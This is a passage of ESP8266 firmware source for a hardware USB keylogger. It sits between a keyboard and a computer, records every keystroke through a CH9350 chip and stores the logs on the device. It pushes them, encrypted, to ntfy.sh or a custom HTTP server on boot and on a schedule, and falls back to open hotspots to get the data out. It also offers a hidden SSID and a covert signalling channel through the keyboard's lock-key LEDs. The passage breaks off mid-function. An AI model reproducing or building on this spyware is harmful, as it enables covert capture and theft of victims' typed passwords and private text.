/************************************** INFO ***********************************
* File Name         : USBkeylogger.ino
* Author            : PushEAX
* Version           : V1.3.1
* Date              : 2022-11-13
* Last Modified     : 2025-06-04
* Description       : USBKeylogger V1/V2 Firmware
* 1. Serial read CH9350 messages, parse key value data
* 2. LittleFS
* 3. Web interface
* 4. AES-128-CBC encrypted push via ntfy.sh or custom HTTP endpoint
* 5. Boot push & scheduled push
* 6. Open hotspot auto-scan fallback when STA push fails
* 7. NTP time sync with configurable server and timezone offset
* 8. OTA firmware upgrade
* 9. Lock-key (Num/Caps/Scroll) state sync via CH9350 0x12 frames
*******************************************************************************/
#include <FS.h>
#include <LittleFS.h>
#include <ESP8266WiFi.h>
#include <ESPAsyncTCP.h>
#include <ESPAsyncWebServer.h>
#include <ESPAsyncDNSServer.h>
#include <ESP8266HTTPClient.h>
#include <ESP8266mDNS.h>
#include <Updater.h>
#include <bearssl/bearssl.h>
#include <time.h>
#include "html.h"
#include "favicon.h"

// Slot path buffer: "/keyLog.99.txt\0" = 16 chars; 20 gives headroom if
// LOG_SLOT_COUNT is ever increased past 9 slots.
#define SLOT_PATH_SIZE 20

// [FIX 2026-07] 修正:经核对 V1 实际原理图,ESP-07S 的 GPIO0(焊盘12)在板上为悬空(NC),
// CH9350L 的 RST 引脚(第3脚)同样悬空,两者并未相连。此前"GPIO0 接 CH9350 RST"的说法
// 来自一份有误的 AI 硬件报告,实际硬件上并不存在该连接。因此固件不应操作 GPIO0,
// 启动时保持其默认状态即可(模块内部已上拉)。

// =======Config=======
const char* Version = "1.3.1";
const char* BuildID = "2026.12.18-security";
const char* versionFile_Path = "/fw_ver.txt";  // persisted firmware version for upgrade detection
const char* logFile_Path = "/keyLog.txt";        // active log (slot 0)
const char* configFile_Path = "/config.json";
const char* STA_SSID_DEFAULT = "Your_Router_SSID";
// Ring of N rotation slots. Slot 0 is the active file (logFile_Path);
// slots 1..N-1 are older snapshots, /keyLog.<n>.txt. Each rotation drops
// only the oldest slot (1/N of total log capacity) instead of half.
const int LOG_SLOT_COUNT = 8;
IPAddress IPAddr(192, 168, 5, 1);
IPAddress subnet(255, 255, 255, 0);
AsyncWebServer webServer(80); // Web server bound to port 80

struct Config {
  String AP_SSID = "USBKeylogger";
  String AP_password = "12345678";
  String AP_hidssid = "0";
  String AP_channel = "2";
  String STA_SSID = STA_SSID_DEFAULT;
  String STA_password = "Your_Router_Password";
  String STA_SSID_2 = "";
  String STA_password_2 = "";
  String STA_SSID_3 = "";
  String STA_password_3 = "";
  String sta_dhcp = "1";
  String sta_ip = "";
  String sta_gateway = "";
  String sta_subnet = "255.255.255.0";
  String sta_dns = "";
  String push_mode = "0";              // 0=off, 1=ntfy.sh, 2=Custom HTTP
  String ntfy_topic = "";              // ntfy.sh topic (auto-generated on first boot)
  String ntfy_server = "http://ntfy.sh";  // ntfy server URL (default public, HTTP only)
  String push_url = "";                // Custom HTTP endpoint
  String push_token = "";              // Custom HTTP Bearer token
  String push_key = "";                // AES-128 encryption key (hex, auto-generated)
  String wifi_probe = "0";            // "1" = auto-probe open hotspots when STA push fails
  String tz_offset = "0";             // timezone offset in hours from UTC (e.g. "8" = UTC+8, "-5" = UTC-5)
  String push_boot = "1";             // "1" = push all logs on boot
  String push_interval = "0";         // push interval in minutes, 0 = disabled
  String push_hmac = "0";             // optional plaintext HMAC-SHA256 header
  String ntp_server = "pool.ntp.org"; // NTP server for time sync
  String web_password = "";           // optional password-only web login
  String setup_complete = "1";       // new installations set this to 0
  String led_rx_lamps = "3";        // LED 下行接收灯数："2" 或 "3"（默认 3）
  String led_rx_record = "1";      // 0 = 只同步三灯，不保存/推送 LED 数据帧
  String log_mode = "0";             // 0=普通文本，1=详细事件，2=原始 HID
  String keyboard_layout = "us";     // us / uk / de / fr
};
Config cfg;
bool STA_configured = false;
uint8_t activeStaSlot = 0;
uint8_t wifiReconnectSlot = 0;
wl_status_t lastWifiStatus = WL_IDLE_STATUS;
String wifiStatusDetail = "尚未连接";
unsigned long wifiPriorityCheckAt = 0;
uint8_t wifiScanState = 0;
uint8_t wifiScanTarget = 1;
const uint8_t WIFI_TEST_IDLE = 0;
const uint8_t WIFI_TEST_START = 1;
const uint8_t WIFI_TEST_CONNECTING = 2;
const uint8_t WIFI_TEST_DONE = 3;
uint8_t wifiTestPhase = WIFI_TEST_IDLE;
unsigned long wifiTestStartedAt = 0;
String wifiTestSSID;
String wifiTestPassword;
wl_status_t wifiTestResult = WL_IDLE_STATUS;
String wifiTestIP;
int wifiTestRSSI = 0;
String settingsPresetSSID;
uint8_t settingsPresetSlot = 0;
String webSessionToken;
String webCsrfToken;
unsigned long webSessionExpiresAt = 0;
IPAddress webSessionIP;
struct LoginRate {
  IPAddress ip;
  uint8_t failures = 0;
  unsigned long windowAt = 0;
  unsigned long blockedUntil = 0;
};
LoginRate loginRate;
char otaSha256[65] = "--";
bool configRestoreSuccess = false;
String configRestoreError;

String logSessionID;
unsigned long lastRecordedEventAt = 0;
const unsigned long logIdleGapMs = 300000UL;
String keyStatsDay;
uint32_t keyStatsToday = 0;
uint32_t keyStatsActiveToday = 0;
uint32_t keyStatsTotal = 0;
uint32_t keyStatsActiveTotal = 0;
unsigned long lastKeyActivityAt = 0;
unsigned long lastKeyStatsSaveAt = 0;
bool keyStatsDirty = false;
const char* keyStatsPath = "/keyStats.txt";

unsigned long lastReconnectAttempt = 0;
const long reconnectInterval = 60000;     // 60s Wi-Fi STA Reconnect Interval
unsigned long lastFlushTime = 0;
const long flushInterval = 5000;          // 5s log flush
unsigned long lastRotationCheck = 0;
const long rotationCheckInterval = 30000; // 30s log size check
size_t maxActiveLogSize = 32 * 1024;      // per-slot cap; recomputed at boot from SPIFFS size
const size_t minReservedBytes = 16 * 1024;// keep at least this much free for config + FS overhead
unsigned long lastSerialByteAt = 0;
unsigned long lastLogWriteAt = 0;
uint32_t logWriteGeneration = 0;
uint32_t pushSyncedGeneration = 0;
const unsigned long logQuietBeforePush = 5000UL;
bool push_configured = false;
bool ntpSynced = false;       // true once a valid NTP timestamp has been logged
bool ntpConfigured = false;   // true once configTime() has been called
bool logRotationBusy = false; // guard against concurrent SPIFFS access during rotation
bool bootRecoveryWindow = true;           // factory reset without auth during first 120s
bool pushPending = true;
// Push-test deferred execution: the /pushTest handler runs inside an AsyncTCP
// lwIP callback where blocking outbound TCP is impossible.  The handler only
// sets pushTestPending; loop() picks it up and calls sendPushTestPayload()
// from the safe main-loop context, then signals pushTestDone.
bool pushTestPending = false;
bool pushTestDone    = false;
uint8_t pushSlot = 0;                     // log slot currently being pushed
size_t pushOffset = 0;                    // bytes already pushed from pushSlot
const char* pushStatePath = "/pushOfs.txt";
const char* probeSavedPath = "/probeSSID.txt";
const uint8_t PROBE_IDLE        = 0;
const uint8_t PROBE_SCANNING    = 1;
const uint8_t PROBE_CONNECTING  = 2;
const uint8_t PROBE_SAVED_TRY   = 3;
uint8_t       probePhase    = PROBE_IDLE;
int           probeNetIdx   = 0;
int           probeNetCount = 0;
unsigned long probePhaseAt  = 0;
unsigned long probeLastAt   = 0;
const unsigned long PROBE_INIT_MS  = 60000UL;
const unsigned long PROBE_RETRY_MS = 10UL*60*1000;
const unsigned long PROBE_SCAN_MS  = 15000UL;
const unsigned long PROBE_CONN_MS  = 12000UL;
unsigned long nextPushAttemptAt = 0;
uint8_t pushFailureCount = 0;
const unsigned long pushRetryMinMs = 5000UL;
const unsigned long pushRetryMaxMs = 300000UL;
unsigned long lastScheduledPushAt = 0;
String pushLastResult = "等待中";
int pushLastHttpCode = 0;
String pushLastFailureReason = "";
String pushLastWifiSSID = "";
bool pushLastDeliveryOK = false;
String pushSessionID;                     // random hex tag per boot — groups all push messages
uint16_t pushSeqNum = 0;                  // sequence number within the session

uint8_t healthActiveMask = 0;
uint8_t healthNotifiedMask = 0;
String healthAlertText = "无";
bool healthAlertPushPending = false;
String healthAlertPushText;
unsigned long healthAlertNextAt = 0;
unsigned long wifiOfflineSince = 0;
unsigned long healthWindowAt = 0;
uint32_t healthBaseSerialErrors = 0;
uint32_t healthBaseLedErrors = 0;

// =======Config=======

FSInfo fsInfo;
File logFile;
bool rebootFlag = false;
bool factoryResetPending = false;
bool logDirty = false;
bool otaSuccess = false;
uint8_t otaLastError = UPDATE_ERROR_OK;
size_t otaWritten = 0;
size_t otaUploaded = 0;
size_t otaMaxPayload = 0;
uint8_t CH9350HidData[8] = {0};
uint8_t CH9350HidData_Old[8] = {0};
char keyValue[128] = "";
bool capslock = false;

// CH9350 frame parser state machine
enum ParserState {
  WAIT_SYNC1,   // expect 0x57
  WAIT_SYNC2,   // expect 0xAB
  WAIT_CMD,     // expect keyboard uplink command
  WAIT_LEN,     // consume length byte
  READ_PAYLOAD  // read and validate the complete CH9350 payload
};

struct Ch9350Parser {
  ParserState state;
  uint8_t frameCmd;
  uint8_t frameLen;
  uint8_t frameIndex;
  uint8_t framePayload[16];
  uint8_t pendingHidData[8];
  unsigned long droppedHidFrames;
  unsigned long droppedChecksumFrames;
};

Ch9350Parser parserMain;

#define DIAG_FRAME_COUNT 12
#define DIAG_FRAME_MAX   20
struct DiagFrame {
  unsigned long at;
  uint8_t len;
  bool downlink;
  uint8_t data[DIAG_FRAME_MAX];
};
DiagFrame diagFrames[DIAG_FRAME_COUNT];
uint8_t diagFrameHead = 0;
uint32_t diagFrameTotal = 0;
unsigned long lastLedByteAt = 0;
unsigned long lastHidFrameAt = 0;
unsigned long lastKeyEventAt = 0;
uint32_t acceptedHidFrames = 0;
char lastHidHex[24] = "--";
char lastKeyText[128] = "--";

struct CsvLogCtx {
  File file;
  int requestedSlot;
  int orderPos;
  bool lineOpen;
  bool finished;
  uint8_t pending[8];
  uint8_t pendingLen;
  uint8_t pendingPos;
};

void diagRecordFrame(bool downlink, uint8_t cmd, const uint8_t* payload, uint8_t len) {
  DiagFrame& slot = diagFrames[diagFrameHead];
  slot.at = millis();
  slot.downlink = downlink;
  slot.len = 0;
  auto append = [&](uint8_t b) {
    if (slot.len < DIAG_FRAME_MAX) slot.data[slot.len++] = b;
  };
  append(0x57);
  append(0xAB);
  append(cmd);
  if (cmd != 0x12 && cmd != 0x82) append(len);
  for (uint8_t i = 0; i < len; i++) append(payload[i]);
  diagFrameHead = (diagFrameHead + 1) % DIAG_FRAME_COUNT;
  diagFrameTotal++;
}

// OTA state
bool otaInProgress = false;
unsigned long otaProgressAt = 0;

AsyncDNSServer dnsServer;

enum PushResult {
  PUSH_DONE,
  PUSH_MORE,
  PUSH_ERROR
};
PushResult pushOneChunk();
void savePushState();
void processHIDFrame();
bool hidReportLooksValid(const uint8_t* report);
static inline bool hidReportHasKey(const uint8_t* report, uint8_t code);
String templateProcessor(const String& var);
void runOpenWifiProbe();

static inline bool isLogAscii(uint8_t b) {
  return b == '\n' || b == '\r' || b == '\t' || (b >= 0x20 && b <= 0x7E);
}

static inline size_t sanitizeLogBytes(uint8_t* data, size_t len) {
  size_t out = 0;
  for (size_t i = 0; i < len; i++) {
    if (isLogAscii(data[i])) data[out++] = data[i];
  }
  return out;
}

// Return the configured timezone offset in seconds.
static long tzOffsetSeconds() {
  return atol(cfg.tz_offset.c_str()) * 3600L;
}

// Format the UTC-offset label for log timestamps, e.g. "UTC", "UTC+8", "UTC-5".
static void tzLabel(char* buf, size_t bufSize) {
  long h = atol(cfg.tz_offset.c_str());
  if (h == 0)      snprintf(buf, bufSize, "UTC");
  else if (h > 0)  snprintf(buf, bufSize, "UTC+%ld", h);
  else             snprintf(buf, bufSize, "UTC%ld", h);  // negative sign included
}

void writeAsciiLog(const char* text) {
  char clean[128];
  size_t out = 0;
  while (*text) {
    uint8_t b = (uint8_t)*text++;
    if (isLogAscii(b) && out + 1 < sizeof(clean)) {
      clean[out++] = (char)b;
    }
  }
  if (out == 0) return;
  size_t written = logFile.write((const uint8_t*)clean, out);
  if (written == 0) return;
  lastLogWriteAt = millis();
  logWriteGeneration++;
  pushPending = true;
}

uint32_t readHardwareRandom() {
  return *((volatile uint32_t*)0x3FF20E44) ^ micros() ^ ESP.getCycleCount();
}

String randomHex(size_t bytes) {
  const char* hex = "0123456789abcdef";
  String out;
  out.reserve(bytes * 2);
  uint32_t rnd = 0;
  for (size_t i = 0; i < bytes; i++) {
    if ((i & 3) == 0) rnd = readHardwareRandom();
    uint8_t b = (rnd >> ((i & 3) * 8)) & 0xFF;
    out += hex[b >> 4];
    out += hex[b & 0x0F];
  }
  return out;
}

String normalizeConfigString(String value) {
  value.trim();
  String lower = value;
  lower.toLowerCase();
  if (lower == "null" || lower == "undefined") return "";
  return value;
}

String forceHttpUrl(String value) {
  value = normalizeConfigString(value);
  if (value.startsWith("https://")) {
    value = "http://" + value.substring(8);
  }
  return value;
}

bool applyGeneratedPushDefaults(const String& uniqueID) {
  bool changed = false;
  cfg.ntfy_topic = normalizeConfigString(cfg.ntfy_topic);
  String ntfyServer = forceHttpUrl(cfg.ntfy_server);
  if (ntfyServer.length() == 0) ntfyServer = "http://ntfy.sh";
  if (ntfyServer != cfg.ntfy_server) {
    cfg.ntfy_server = ntfyServer;
    changed = true;
  }
  String pushUrl = forceHttpUrl(cfg.push_url);
  if (pushUrl != cfg.push_url) {
    cfg.push_url = pushUrl;
    changed = true;
  }
  cfg.push_token = normalizeConfigString(cfg.push_token);
  cfg.push_key = normalizeConfigString(cfg.push_key);
  String lowerID = uniqueID;
  lowerID.toLowerCase();
  String legacyTopic = "keylog-" + lowerID;
  if (cfg.ntfy_topic.length() == 0 || cfg.ntfy_topic == legacyTopic) {
    cfg.ntfy_topic = legacyTopic + "-" + randomHex(12);
    changed = true;
  }
  if (cfg.push_key.length() == 0) {
    cfg.push_key = randomHex(16);
    changed = true;
  }
  return changed;
}

bool currentPushConfigured() {
  return (cfg.push_mode == "1" && cfg.ntfy_topic.length() > 0)
      || (cfg.push_mode == "2" && cfg.push_url.length() > 0);
}

String currentUniqueID() {
  String mac = WiFi.macAddress();
  mac.replace(":", "");
  return mac.substring(6);
}

void writeJsonEscaped(File& file, const String& value) {
  for (size_t i = 0; i < value.length(); i++) {
    char c = value[i];
    if (c == '"' || c == '\\') {
      file.write('\\');
      file.write(c);
    } else if (c == '\n') {
      file.print("\\n");
    } else if (c == '\r') {
      file.print("\\r");
    } else if (c == '\t') {
      file.print("\\t");
    } else if ((uint8_t)c >= 0x20) {
      file.write(c);
    }
  }
}

void writeJsonField(File& file, const char* key, const String& value, bool comma) {
  if (comma) file.write(',');
  file.write('"');
  file.print(key);
  file.print("\":\"");
  writeJsonEscaped(file, value);
  file.write('"');
}

bool readJsonString(const String& json, const char* key, String& out) {
  String needle = "\"";
  needle += key;
  needle += "\"";
  int pos = json.indexOf(needle);
  if (pos < 0) return false;
  pos = json.indexOf(':', pos + needle.length());
  if (pos < 0) return false;
  pos++;
  while (pos < (int)json.length() &&
         (json[pos] == ' ' || json[pos] == '\n' || json[pos] == '\r' || json[pos] == '\t')) pos++;
  if (pos >= (int)json.length() || json[pos] != '"') return false;
  pos++;
  out = "";
  while (pos < (int)json.length()) {
    char c = json[pos++];
    if (c == '"') return true;
    if (c == '\\' && pos < (int)json.length()) {
      char e = json[pos++];
      if      (e == 'n') out += '\n';
      else if (e == 'r') out += '\r';
      else if (e == 't') out += '\t';
      else if (e == 'b' || e == 'f') { /* discard */ }
      else if (e == 'u') {
        // Decode \uXXXX; only emit printable ASCII (U+0020..U+007E).
        int avail = (int)json.length() - pos;
        if (avail >= 4) {
          unsigned int cp = 0;
          bool ok = true;
          for (int k = 0; k < 4; k++) {
            char h = json[pos + k];
            if      (h >= '0' && h <= '9') cp = cp * 16 + (h - '0');
            else if (h >= 'a' && h <= 'f') cp = cp * 16 + (h - 'a' + 10);
            else if (h >= 'A' && h <= 'F') cp = cp * 16 + (h - 'A' + 10);
            else { ok = false; break; }
          }
          pos += 4;
          if (ok && cp >= 0x20 && cp <= 0x7E) out += (char)cp;
        }
      } else {
        out += e;
      }
    } else {
      out += c;
    }
  }
  return false;
}

bool loadConfigFile() {
  File configFile = LittleFS.open(configFile_Path, "r");
  if (!configFile) return false;
  if (configFile.size() > 4096) {
    configFile.close();
    return false;
  }
  String json;
  json.reserve(configFile.size() + 1);
  while (configFile.available()) json += (char)configFile.read();
  configFile.close();

  if (!readJsonString(json, "AP_SSID", cfg.AP_SSID) ||
      !readJsonString(json, "AP_password", cfg.AP_password) ||
      !readJsonString(json, "AP_hidssid", cfg.AP_hidssid) ||
      !readJsonString(json, "STA_SSID", cfg.STA_SSID) ||
      !readJsonString(json, "STA_password", cfg.STA_password)) {
    return false;
  }

  String value;
  if (readJsonString(json, "AP_channel", value))   cfg.AP_channel   = normalizeConfigString(value);
  if (readJsonString(json, "STA_SSID_2", value))   cfg.STA_SSID_2   = normalizeConfigString(value);
  if (readJsonString(json, "STA_password_2", value)) cfg.STA_password_2 = normalizeConfigString(value);
  if (readJsonString(json, "STA_SSID_3", value))   cfg.STA_SSID_3   = normalizeConfigString(value);
  if (readJsonString(json, "STA_password_3", value)) cfg.STA_password_3 = normalizeConfigString(value);
  if (readJsonString(json, "sta_dhcp", value))     cfg.sta_dhcp     = normalizeConfigString(value);
  if (readJsonString(json, "sta_ip", value))       cfg.sta_ip       = normalizeConfigString(value);
  if (readJsonString(json, "sta_gateway", value))  cfg.sta_gateway  = normalizeConfigString(value);
  if (readJsonString(json, "sta_subnet", value))   cfg.sta_subnet   = normalizeConfigString(value);
  if (readJsonString(json, "sta_dns", value))      cfg.sta_dns      = normalizeConfigString(value);
  if (readJsonString(json, "push_mode", value))    cfg.push_mode    = normalizeConfigString(value);
  if (readJsonString(json, "ntfy_topic", value))   cfg.ntfy_topic   = normalizeConfigString(value);
  if (readJsonString(json, "ntfy_server", value))  cfg.ntfy_server  = normalizeConfigString(value);
  if (readJsonString(json, "push_url", value))     cfg.push_url     = normalizeConfigString(value);
  if (readJsonString(json, "push_token", value))   cfg.push_token   = normalizeConfigString(value);
  if (readJsonString(json, "push_key", value))     cfg.push_key     = normalizeConfigString(value);
  if (readJsonString(json, "wifi_probe", value))   cfg.wifi_probe   = normalizeConfigString(value);
  if (readJsonString(json, "tz_offset", value))    cfg.tz_offset    = normalizeConfigString(value);
  if (readJsonString(json, "push_boot", value))    cfg.push_boot    = normalizeConfigString(value);
  if (readJsonString(json, "push_interval", value)) cfg.push_interval = normalizeConfigString(value);
  if (readJsonString(json, "push_hmac", value))    cfg.push_hmac    = normalizeConfigString(value);
  if (readJsonString(json, "ntp_server", value))   cfg.ntp_server   = normalizeConfigString(value);
  if (readJsonString(json, "web_password", value)) cfg.web_password = normalizeConfigString(value);
  if (readJsonString(json, "setup_complete", value)) cfg.setup_complete = normalizeConfigString(value);
  if (readJsonString(json, "led_rx_lamps", value)) cfg.led_rx_lamps = normalizeConfigString(value);
  if (readJsonString(json, "led_rx_record", value)) cfg.led_rx_record = normalizeConfigString(value);
  if (readJsonString(json, "log_mode", value)) cfg.log_mode = normalizeConfigString(value);
  if (readJsonString(json, "keyboard_layout", value)) cfg.keyboard_layout = normalizeConfigString(value);
  if (cfg.led_rx_lamps != "2" && cfg.led_rx_lamps != "3") cfg.led_rx_lamps = "3";
  if (cfg.led_rx_record != "0") cfg.led_rx_record = "1";
  if (cfg.log_mode != "0" && cfg.log_mode != "1" && cfg.log_mode != "2") cfg.log_mode = "0";
  if (cfg.push_hmac != "1") cfg.push_hmac = "0";
  if (cfg.keyboard_layout != "us" && cfg.keyboard_layout != "uk" &&
      cfg.keyboard_layout != "de" && cfg.keyboard_layout != "fr") cfg.keyboard_layout = "us";
  return true;
}

void writeConfigFields(File& file, bool includeSecrets) {
  writeJsonField(file, "AP_SSID", cfg.AP_SSID, false);
  if (includeSecrets) writeJsonField(file, "AP_password", cfg.AP_password, true);
  writeJsonField(file, "AP_hidssid", cfg.AP_hidssid, true);
  writeJsonField(file, "AP_channel", cfg.AP_channel, true);
  writeJsonField(file, "STA_SSID", cfg.STA_SSID, true);
  if (includeSecrets) writeJsonField(file, "STA_password", cfg.STA_password, true);
  writeJsonField(file, "STA_SSID_2", cfg.STA_SSID_2, true);
  if (includeSecrets) writeJsonField(file, "STA_password_2", cfg.STA_password_2, true);
  writeJsonField(file, "STA_SSID_3", cfg.STA_SSID_3, true);
  if (includeSecrets) writeJsonField(file, "STA_password_3", cfg.STA_password_3, true);
  writeJsonField(file, "sta_dhcp", cfg.sta_dhcp, true);
  writeJsonField(file, "sta_ip", cfg.sta_ip, true);
  writeJsonField(file, "sta_gateway", cfg.sta_gateway, true);
  writeJsonField(file, "sta_subnet", cfg.sta_subnet, true);
  writeJsonField(file, "sta_dns", cfg.sta_dns, true);
  writeJsonField(file, "push_mode", cfg.push_mode, true);
  if (includeSecrets) writeJsonField(file, "ntfy_topic", cfg.ntfy_topic, true);
  writeJsonField(file, "ntfy_server", cfg.ntfy_server, true);
  writeJsonField(file, "push_url", cfg.push_url, true);
  if (includeSecrets) writeJsonField(file, "push_token", cfg.push_token, true);
  if (includeSecrets) writeJsonField(file, "push_key", cfg.push_key, true);
  writeJsonField(file, "wifi_probe", cfg.wifi_probe, true);
  writeJsonField(file, "tz_offset", cfg.tz_offset, true);
  writeJsonField(file, "push_boot", cfg.push_boot, true);
  writeJsonField(file, "push_interval", cfg.push_interval, true);
  writeJsonField(file, "push_hmac", cfg.push_hmac, true);
  writeJsonField(file, "ntp_server", cfg.ntp_server, true);
  if (includeSecrets) writeJsonField(file, "web_password", cfg.web_password, true);
  writeJsonField(file, "setup_complete", cfg.setup_complete, true);
  writeJsonField(file, "led_rx_lamps", cfg.led_rx_lamps, true);
  writeJsonField(file, "led_rx_record", cfg.led_rx_record, true);
  writeJsonField(file, "log_mode", cfg.log_mode, true);
  writeJsonField(file, "keyboard_layout", cfg.keyboard_layout, true);
}

bool writeConfigFile() {
  const char* tmpPath = "/config.tmp";
  File configFile = LittleFS.open(tmpPath, "w");
  if (!configFile) return false;
  configFile.write('{');
  writeConfigFields(configFile, true);
  configFile.write('}');
  configFile.close();
  if (LittleFS.exists(configFile_Path)) LittleFS.remove(configFile_Path);
  return LittleFS.rename(tmpPath, configFile_Path);
}

// [FIX 2026-07] 启动串口日志:原固件开机几乎不向串口输出任何信息,
// 导致无法通过 TXD 判断固件是否运行。打开此开关后,可通过在 ESP-07S
// TXD 焊盘(16脚)焊一根线接 USB-TTL 的 RX,用 115200 波特率观察启动过程。
#define BOOT_DEBUG_SERIAL 1

#if BOOT_DEBUG_SERIAL
  #define BOOT_LOG(...)  do { Serial.printf(__VA_ARGS__); Serial.println(); } while (0)
#else
  #define BOOT_LOG(...)  do {} while (0)
#endif

// ── 快速断电恢复（无硬件复位键场景）────────────────────────────────
// 用途：忘记热点密码或 Web 访问密码时，无需串口/复位键即可恢复默认。
// 触发方法：快速断电重插 RECOVERY_BOOT_THRESHOLD 次，每次上电时间
// 不超过 RECOVERY_STABLE_MS。达成后删除 config.json（热点/Web 登录
// 恢复默认），键盘记录、推送状态、版本标记均保留。
// 原理：/boot.cnt 每次开机 +1，稳定运行 RECOVERY_STABLE_MS 后由 loop() 清零。
#define RECOVERY_BOOT_THRESHOLD 5
#define RECOVERY_STABLE_MS    20000UL

// ── 锁定键状态同步 + LED 下行接收（CH9350 0x12 帧 LED 字节）────────
// 硬件：UART-9350 排针 RX 焊盘（下行线）飞线到 ESP-07S GPIO4 (模块 Pin13)。
// 上位机 CH9350 把三个锁定键真实状态放在 0x12 帧 Byte[7]，随 ~1s 心跳下发，
// 用途一：capslock 心跳纠偏、NumLock 感知的小键盘解析、首页状态显示；
// 用途二：LED 下行隐蔽接收（时序无关，符号驱动，协议见 docs/led_channel.md）。
#define LED_RX_ENABLE        1      // 0 = 整体编译关闭该功能
#define LED_RX_PIN           4      // 软件串口 RX 引脚
#define LED_RX_MAX_LEN       64     // 单帧最大数据字节
#define LED_RX_PREAMBLE_MIN  6      // 锁定所需最少前导符号数（数据位全 0）
#define LED_RX_SYMBOL_TIMEOUT_MS 60000UL // 接收会话期间无新符号超时
#define LED_RX_LOG_PATH      "/ledRx.txt"
#define LED_RX_LOG_MAX       32768  // 超过则保留后半截断

#if LED_RX_ENABLE

#include <SoftwareSerial.h>

#if BOOT_DEBUG_SERIAL
  #define LEDRX_LOG(...)  do { Serial.printf(__VA_ARGS__); Serial.println(); } while (0)
#else
  #define LEDRX_LOG(...)  do {} while (0)
#endif

SoftwareSerial ledSerial;

// ── 下行 UART 帧解析状态机 ─────────────────────────────────────────
// 帧格式：57 AB CMD ...
//   0x12: 固定 11 字节（上位机→下位机状态帧，Byte[7]=LED：bit0 Num / bit1 Caps / bit2 Scroll）
//   0x82: 固定 4 字节（心跳）
//   0x80/0x81/0x83/0x85/0x86/0x87/0x88: 4 + LEN 字节
// 未知命令字滑窗 1 字节重同步。
enum LedUartState { LU_SYNC1, LU_SYNC2, LU_CMD, LU_LEN, LU_SKIP, LU_READ12 };
LedUartState luState = LU_SYNC1;
uint8_t luSkip = 0;
uint8_t luBuf[8];   // 0x12 帧的 Byte[3..10]
uint8_t luIdx = 0;

// ── 锁定键真实状态（来自 0x12 帧 Byte[7]，每秒心跳同步）────────────
// ledSeen=false 表示下行线未接入/无数据，所有相关行为与旧固件一致（优雅降级）。
bool ledNumOn = false;
bool ledCapsOn = false;
bool ledScrollOn = false;
bool ledSeen = false;

// ── LED 下行接收解码器（时序无关，符号驱动）────────────────────────
// 符号 = LED 字节的一次"变化"（相邻重复字节去重，空闲心跳会重复同一字节）。
// 灯角色（灯数 n = cfg.led_rx_lamps，2~3）：最后一盏（n=3 Scroll / n=2 Caps）
// 为时钟位，每个符号必须翻转；其余 n-1 盏按 [Num, Caps] 顺序为数据位，
// LSB 优先拼成比特流，每 8 bit 组一个字节。
// 帧格式：[前导 ≥6 符号数据全 0][0x7E][LEN 1..64][DATA][CRC8/SMBUS 覆盖
// LEN+DATA][结束 0x7E]。CRC 错 / 长度非法 / 时钟位不翻 / 60s 无新符号
// → 中止回 IDLE 并计数。
enum LedRxState { LR_IDLE,    // 收集前导（数据全 0 的符号）
                  LR_ARMED,   // 前导达标，滑窗等待起始字节 0x7E 对齐
                  LR_RECV };  // 按字节边界组帧
LedRxState lrState = LR_IDLE;
uint8_t lrLastByte = 0;         // 上一个 LED 字节（去重 + 时钟沿比较）
bool    lrByteSeen = false;
uint8_t lrZeroCount = 0;        // IDLE 中连续数据全 0 的前导符号数
uint8_t lrWindow = 0;           // ARMED 滑窗（最近 8 个数据位）
uint8_t lrBitAcc = 0;           // RECV 组字节累加器
uint8_t lrBitCount = 0;
uint8_t lrFrame[2 + LED_RX_MAX_LEN]; // [0]=LEN [1..LEN]=DATA（CRC/END 校验后丢弃）
uint8_t lrByteIdx = 0;
uint8_t lrDataLen = 0;
unsigned long lrLastSymbolAt = 0;
unsigned long ledRxFramesOk = 0;
unsigned long ledRxCrcErr = 0;
unsigned long ledRxLenErr = 0;
unsigned long ledRxJamErr = 0;
unsigned long ledRxTimeouts = 0;
uint32_t ledRxSeq = 0;
unsigned long lastLedFrameAt = 0;
char lastLedFrameTimestamp[64] = "--";
bool ledRxPushPending = false;      // 推送在 loop() 主上下文执行
String ledRxPushText;
unsigned long ledRxPushNextAt = 0;
uint8_t ledRxPushFailures = 0;

// 当前配置的灯数（2~3，默认 3，非法值兜底）
static inline uint8_t ledRxLamps() {
  return cfg.led_rx_lamps == "2" ? 2 : 3;
}

// 解码会话是否激活（前导中/等待起始字节/组字节中）——激活期间暂停
// 锁定键纠偏，因为此时 LED 状态是发送端操纵的假状态
static inline bool ledRxSessionActive() {
  return lrState != LR_IDLE || lrZeroCount > 0;
}

// ── 锁定键状态同步 ─────────────────────────────────────────────────
// 每个 0x12 帧的 LED 字节都带有三个锁定键的真实绝对状态（bit0 Num /
// bit1 Caps / bit2 Scroll），比 0x39 按键沿跟踪更可靠，用作每秒纠偏。
static void ledRxSyncLockKeys(uint8_t sample) {
  if (ledRxSessionActive()) return;   // 下行传输中，LED 是假状态，跳过
  bool num    = (sample & 0x01) != 0;
  bool caps   = (sample & 0x02) != 0;
  bool scroll = (sample & 0x04) != 0;
  if (!ledSeen) {                   // 首个样本：静默建立基线，不写键盘日志
    ledSeen = true;
    ledNumOn = num;
    ledCapsOn = caps;
    ledScrollOn = scroll;
    capslock = caps;
    LEDRX_LOG("[LEDRX] 锁定键基线: Num=%d Caps=%d Scroll=%d", num, caps, scroll);
    return;
  }
  if (num != ledNumOn) {
    ledNumOn = num;
    recordLogEvent(num ? "[Num:on]" : "[Num:off]");
    LEDRX_LOG("[LEDRX] NumLock -> %s", num ? "on" : "off");
  }
  if (caps != ledCapsOn) {
    ledCapsOn = caps;
    recordLogEvent(caps ? "[Caps:on]" : "[Caps:off]");
    LEDRX_LOG("[LEDRX] CapsLock -> %s", caps ? "on" : "off");
  }
  if (scroll != ledScrollOn) {
    ledScrollOn = scroll;
    recordLogEvent(scroll ? "[Scroll:on]" : "[Scroll:off]");
    LEDRX_LOG("[LEDRX] ScrollLock -> %s", scroll ? "on" : "off");
  }
  capslock = ledCapsOn;             // 心跳纠偏（0x39 按键沿仍作即时响应）
}

// NumLock 关闭时的小键盘导航键名（0x59..0x63）；nullptr = 不输出（KP5）。
// 0x54..0x57 (/ * - +) 与 0x58 (Enter) 不受影响。
static const char* keypadNavName(uint8_t code) {
  switch (code) {
    case 0x59: return "[End]";      // KP1
    case 0x5A: return "[Down]";     // KP2
    case 0x5B: return "[PageDown]"; // KP3
    case 0x5C: return "[Left]";     // KP4
    case 0x5D: return nullptr;      // KP5
    case 0x5E: return "[Right]";    // KP6
    case 0x5F: return "[Home]";     // KP7
    case 0x60: return "[Up]";       // KP8
    case 0x61: return "[PageUp]";   // KP9
    case 0x62: return "[Ins]";      // KP0
